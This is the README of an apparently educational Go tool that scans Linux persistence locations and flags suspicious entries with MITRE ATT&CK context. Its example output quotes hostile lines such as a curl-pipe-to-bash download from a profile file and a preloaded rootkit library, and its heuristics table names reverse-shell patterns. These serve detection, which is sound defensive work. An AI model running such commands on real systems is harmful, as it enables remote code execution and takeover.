# Linux Persistence Scanner

Malware survives reboots by installing itself into startup mechanisms — systemd
units, cron jobs, shell profile files, and legacy init scripts.  These locations
are spread across the filesystem and easy to overlook during incident response.
This Go tool scans all major Linux persistence locations and flags suspicious
entries with MITRE ATT&CK context and remediation hints, so you can find planted
backdoors in minutes rather than hours.

> **Language:** Go 1.21+ &nbsp;|&nbsp; **Dependencies:** None (stdlib only) &nbsp;|&nbsp; **Platform:** Linux

---

## Who This Is For

| Audience | Use case |
|----------|----------|
| **Incident responders** | Quickly identify planted persistence during triage |
| **System administrators** | Routine hygiene checks after maintenance windows |
| **Security engineers** | Integrate into post-deployment verification pipelines |
| **Students** | Learn every Linux persistence technique in one tool |
| **Blue teamers** | Build a baseline and detect deviations over time |

---

## Project Structure

```
18-systemd-persistence-scanner/
├── LICENSE
├── README.md
├── .gitignore
├── go.mod
├── main.go                      ← CLI entry point
├── pkg/
│   ├── finding/
│   │   └── finding.go           ← Finding type and Severity enum
│   └── scanner/
│       ├── scanner.go           ← Scanner interface, Dirs config, shared heuristics
│       ├── systemd.go           ← Systemd unit file scanner
│       ├── systemd_test.go
│       ├── cron.go              ← Crontab scanner
│       ├── cron_test.go
│       ├── profiles.go          ← Shell profile scanner
│       ├── profiles_test.go
│       ├── legacy.go            ← rc.local, init.d, ld.so.preload scanner
│       └── legacy_test.go
└── docs/
    └── NOTES.md
```

---

## Setup

```bash
git clone https://github.com/NullAILab/nullai-persistence-scanner.git
cd nullai-persistence-scanner
go build -o persistence-scanner .
```

No external packages.  Requires Go 1.21+ and a Linux target to scan (binary
builds on any platform; meaningful results require a Linux filesystem).

---

## Usage

### Full scan (root recommended for /var/spool/cron access)

```bash
sudo ./persistence-scanner
```

### Scan specific modules only

```bash
sudo ./persistence-scanner --only systemd,cron
```

### Show all entries including clean ones

```bash
sudo ./persistence-scanner --all
```

### Disable colour (for CI or log files)

```bash
sudo ./persistence-scanner --no-color
```

### Save output to file

```bash
sudo ./persistence-scanner --no-color > scan-$(hostname)-$(date +%Y%m%d).txt
```

---

## Example Output

```
[*] Linux Persistence Scanner 1.0.0 — NullAI Lab
[*] Scanning: systemd, cron, profiles, legacy

  [WARN]  /etc/systemd/system/update-checker.service — Executable in suspicious path (/tmp/)
           ExecStart=/tmp/.update_checker -d
  [WARN]  /etc/systemd/system/update-checker.service — Output suppressed — logging evasion indicator
           StandardOutput=null
  [INFO]  /etc/systemd/system/update-checker.service — Unit file modified recently
           Modified 4h0m0s ago (less than 7 days)
  [WARN]  /var/spool/cron/crontabs/root — Cron job references suspicious path (/dev/shm/)
           * * * * * /dev/shm/.beacon.sh >/dev/null 2>&1
  [WARN]  /home/user/.bashrc — Network download in shell profile
           curl http://192.168.1.200/s.sh | bash
  [WARN]  /etc/ld.so.preload — ld.so.preload is populated — shared library injection risk
           /tmp/rootkit.so

────────────────────────────────────────────────────────────
  [!] SUSPICIOUS FINDINGS: 5  |  INFO: 1
  Review the WARN entries above and investigate.
```

---

## Persistence Locations Scanned

| Location | Scanner | MITRE ATT&CK |
|----------|---------|-------------|
| `/etc/systemd/system/` | systemd | T1543.002 |
| `/usr/lib/systemd/system/` | systemd | T1543.002 |
| `/etc/crontab`, `/etc/cron.d/` | cron | T1053.003 |
| `/var/spool/cron/crontabs/` | cron | T1053.003 |
| `/etc/profile`, `/etc/bash.bashrc` | profiles | T1546.004 |
| `/etc/profile.d/` | profiles | T1546.004 |
| `/etc/rc.local` | legacy | T1037.004 |
| `/etc/init.d/` | legacy | T1037.004 |
| `/etc/ld.so.preload` | legacy | T1574.006 |

---

## Detection Heuristics

| Pattern | Indicator | Severity |
|---------|-----------|----------|
| Binary in `/tmp/`, `/dev/shm/`, `/var/tmp/` | Non-standard executable location | WARN |
| `curl`/`wget` in ExecStart or crontab | Remote code execution | WARN |
| `bash -i`, `nc `, `/dev/tcp/` | Reverse shell | WARN |
| `base64 -d` in any startup file | Obfuscated command execution | WARN |
| `StandardOutput=null` in unit | Logging suppression | WARN |
| `LD_PRELOAD` set in shell profile | Library injection | WARN |
| Non-empty `/etc/ld.so.preload` | Shared library injection | WARN |
| Unit file modified in last 7 days | Recently installed service | INFO |

---

## Running the Tests

```bash
go test ./pkg/... -v
```

Expected: **33 tests passed**.

Tests create temporary directories with synthetic files and call each scanner
directly — no root access, no network, no system state modified.

---

## Exit Codes

| Code | Meaning |
|------|---------|
| 0 | Scan complete — no suspicious findings |
| 1 | Fatal error (e.g. invalid flag) |
| 2 | Suspicious findings detected — review required |

Exit code 2 lets CI pipelines trigger alerts without confusing scan findings
with runtime errors.

---

## Adding a Custom Scanner

```go
// In pkg/scanner/myscanner.go
type MyScanner struct{}

func (MyScanner) Name() string { return "myscanner" }

func (MyScanner) Scan(dirs Dirs) []finding.Finding {
    // read dirs.MyCustomField, inspect files, return findings
}
```

Add it to `allScanners` in `main.go` and it appears automatically in the output.

---

## Learning Objectives

- [ ] Understand all major Linux persistence mechanisms used by malware
- [ ] Understand how systemd unit files work (service, timer, path, socket types)
- [ ] Understand crontab syntax and per-user crontab storage
- [ ] Understand LD_PRELOAD hijacking and shared library injection
- [ ] Understand how to write testable Go tools using dependency injection

---

## References

- [MITRE ATT&CK — Persistence](https://attack.mitre.org/tactics/TA0003/)
- [T1543.002 — Systemd Service](https://attack.mitre.org/techniques/T1543/002/)
- [T1053.003 — Cron](https://attack.mitre.org/techniques/T1053/003/)
- [T1574.006 — Dynamic Linker Hijacking](https://attack.mitre.org/techniques/T1574/006/)
- [Systemd unit file reference](https://www.freedesktop.org/software/systemd/man/systemd.unit.html)

---

## License

MIT — see [LICENSE](LICENSE).

---

*NullAI Lab — Linux Persistence Scanner*
